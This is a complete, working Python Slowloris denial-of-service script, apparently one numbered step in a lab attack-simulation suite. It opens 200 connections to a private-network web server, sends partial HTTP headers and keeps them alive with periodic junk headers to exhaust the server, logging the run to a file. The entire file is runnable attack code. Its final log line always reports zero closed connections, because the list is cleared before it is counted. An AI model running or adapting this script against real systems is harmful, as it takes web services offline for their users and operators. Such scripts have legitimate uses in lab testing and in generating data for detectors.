#!/usr/bin/env python3
# 3. DoS Attack - Slowloris (slow HTTP headers)
import socket
import random
import time
import sys
import threading
from datetime import datetime

TARGET = "172.30.0.20"
TARGET_PORT = 80
CONNECTIONS = 200
DURATION = int(sys.argv[1]) if len(sys.argv) > 1 else 30
LOG_FILE = "/tmp/attack_logs/dos.log"

def log(msg):
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    line = f"[{ts}] {msg}"
    with open(LOG_FILE, "a") as f:
        f.write(line + "\n")
    print(line)

log(f"START dos (slowloris) attack: {CONNECTIONS} connections, {DURATION}s")

sockets = []

def slowloris_worker():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(4)
        s.connect((TARGET, TARGET_PORT))
        # Send partial GET request
        s.send(b"GET /?%d HTTP/1.1\r\n" % random.randint(0, 2000))
        s.send(b"User-Agent: Mozilla/5.0\r\n")
        s.send(b"Accept-language: en-US\r\n")
        sockets.append(s)
    except Exception:
        pass

def keepalive_worker():
    while True:
        for s in list(sockets):
            try:
                s.send(b"X-a: %d\r\n" % random.randint(1, 5000))
            except Exception:
                sockets.remove(s)
        time.sleep(10)

# Build connections
for i in range(CONNECTIONS):
    t = threading.Thread(target=slowloris_worker)
    t.daemon = True
    t.start()
    time.sleep(0.05)

log(f"Established {len(sockets)} slow connections")

# Keep alive
keeper = threading.Thread(target=keepalive_worker)
keeper.daemon = True
keeper.start()

time.sleep(DURATION)

# Cleanup
for s in sockets:
    try:
        s.close()
    except:
        pass
sockets.clear()

log(f"END dos attack (closed {len(sockets)} connections)")
